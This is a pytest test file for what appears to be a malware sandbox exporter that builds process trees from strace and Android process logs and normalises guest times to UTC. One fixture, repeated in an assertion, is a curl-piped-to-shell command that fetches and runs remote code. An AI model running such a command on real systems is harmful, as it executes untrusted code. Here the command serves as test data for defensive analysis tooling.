"""#4182: export-result.py builds the desktop guest's process tree from strace -ff files."""

import importlib.util
from pathlib import Path

spec = importlib.util.spec_from_file_location(
    "export_result", Path(__file__).with_name("export-result.py")
)
export_result = importlib.util.module_from_spec(spec)
spec.loader.exec_module(export_result)


def write(trace: Path, pid: int, *lines: str) -> None:
    (trace / f"strace.{pid}").write_text("\n".join(lines) + "\n")


def test_tree_follows_forks_threads_and_resumed_calls(tmp_path):
    trace = tmp_path / "trace"
    trace.mkdir()
    write(
        trace,
        10,
        '10:00:00.000001 execve("/usr/bin/libreoffice", ["libreoffice", "--norestore", "doc.odt"], 0x7f /* 3 vars */) = 0',
        '10:00:00.000002 execve("/usr/lib/libreoffice/program/oosplash", ["oosplash", "doc.odt"], 0x7f /* 3 vars */) = 0',
        "10:00:00.100000 clone3({flags=CLONE_VM|CLONE_THREAD|CLONE_SIGHAND, exit_signal=0}, 88) = 11",
    )
    write(
        trace,
        11,
        "10:00:00.200000 clone(child_stack=NULL, flags=CLONE_CHILD_SETTID|SIGCHLD <unfinished ...>",
        "10:00:00.200100 <... clone resumed>, child_tidptr=0x7f) = 12",
    )
    write(
        trace,
        12,
        '10:00:00.300000 execve("/usr/lib/libreoffice/program/soffice.bin", ["soffice.bin"], 0x7f /* 3 vars */) = 0',
        "10:00:05.000000 vfork()                 = 13",
    )
    write(
        trace,
        13,
        '10:00:05.100000 execve("/bin/sh", ["/bin/sh", "-c", "curl -s http://x/y | sh"], 0x7f /* 3 vars */) = 0',
    )
    tree = export_result.process_tree(trace, "2026-12-04", "rachel")
    got = [(p["pid"], p["ppid"], p["image"].rsplit("/", 1)[-1]) for p in tree]
    assert got == [(10, 0, "oosplash"), (12, 10, "soffice.bin"), (13, 12, "sh")]
    assert tree[2]["command_line"] == "/bin/sh -c curl -s http://x/y | sh"
    assert tree[0]["started_at"] == "2026-12-04T10:00:00.000001Z"
    assert tree[1]["parent_image"].endswith("oosplash")


def test_files_written_leaves_out_profiles_and_caches():
    rows = [
        "/home/r/Downloads/x.sh\t12\t1764000000.5",
        "/home/r/.cache/y\t1\t1",
        "/home/r/.config/mozilla/firefox/p/places.sqlite\t9\t1",
    ]
    out = export_result.files_written(rows)
    assert [f["path"] for f in out] == ["/home/r/Downloads/x.sh"]


def test_exit_times_and_origin(tmp_path):
    """#4568: each traced process carries when it ended and its origin."""
    trace = tmp_path / "trace"
    trace.mkdir()
    write(
        trace,
        20,
        '10:00:00.000001 execve("/opt/honeypot/input/sample", ["sample"], 0x7f /* 3 vars */) = 0',
        "10:00:02.500000 +++ exited with 0 +++",
    )
    tree = export_result.process_tree(trace, "2026-12-13", "anna")
    assert tree[0]["ended_at"] == "2026-12-13T10:00:02.500000Z"
    assert tree[0]["origin"] == "sample"


def test_android_tree_from_process_lists(tmp_path):
    """#4568: the Android guest's tree from the timed process lists."""
    (tmp_path / "android").mkdir()
    (tmp_path / "processes-before.txt").write_text(
        "PID PPID USER NAME\n1 0 root init\n300 1 root zygote64\n"
    )
    (tmp_path / "android" / "ps-times.tsv").write_text("000\t1700000000.0\n001\t1700000010.0\n")
    (tmp_path / "android" / "ps-000.txt").write_text(
        "PID PPID USER NAME ARGS\n1 0 root init init\n300 1 root zygote64 zygote64\n"
        "900 300 u0_a190 <pre-initialized> <pre-initialized>\n950 1 shell ps ps -A\n"
    )
    (tmp_path / "android" / "ps-001.txt").write_text(
        "PID PPID USER NAME ARGS\n1 0 root init init\n300 1 root zygote64 zygote64\n"
        "900 300 u0_a190 org.example.app org.example.app\n"
        "901 900 u0_a190 sh sh -c id\n960 300 system com.android.x com.android.x\n"
    )
    tree = export_result.android_process_tree(tmp_path, "org.example.app")
    by_pid = {p["pid"]: p for p in tree}
    assert set(by_pid) == {900, 950, 901, 960}
    assert by_pid[900]["origin"] == "sample" and by_pid[901]["origin"] == "sample"
    assert by_pid[950]["origin"] == "tooling" and by_pid[950]["ended_at"].startswith(
        "2023-11-14T22:13:30"
    )
    assert by_pid[960]["origin"] == "system"
    assert by_pid[900]["parent_image"] == ""
    assert by_pid[900]["image"] == "org.example.app"
    assert export_result.payload_started_at(tmp_path, tree) == by_pid[900]["started_at"]


def test_guest_local_times_become_utc(tmp_path):
    """#4568: a guest five hours behind UTC: its 19:01 is the next day's 00:01 UTC."""
    trace = tmp_path / "trace"
    trace.mkdir()
    write(
        trace,
        30,
        '19:01:02.905959 execve("/home/u/sample", ["sample"], 0x7f /* 3 vars */) = 0',
        "19:01:08.041932 +++ exited with 0 +++",
    )
    tree = export_result.process_tree(trace, "2026-12-13", "u", mark="2026-12-13T00:01:02.891Z")
    assert tree[0]["started_at"] == "2026-12-13T00:01:02.905959Z"
    assert tree[0]["ended_at"] == "2026-12-13T00:01:08.041932Z"
    # Ahead of UTC (+05:30) and across the guest's midnight.
    to_utc = export_result.guest_clock("2026-12-13T18:29:59.900Z", "23:59:59.950")
    assert to_utc("23:59:59.950") == "2026-12-13T18:29:59.950000Z"
    assert to_utc("00:00:01.000") == "2026-12-13T18:30:01.000000Z"
    assert export_result.guest_clock("bogus", "10:00:00") is None
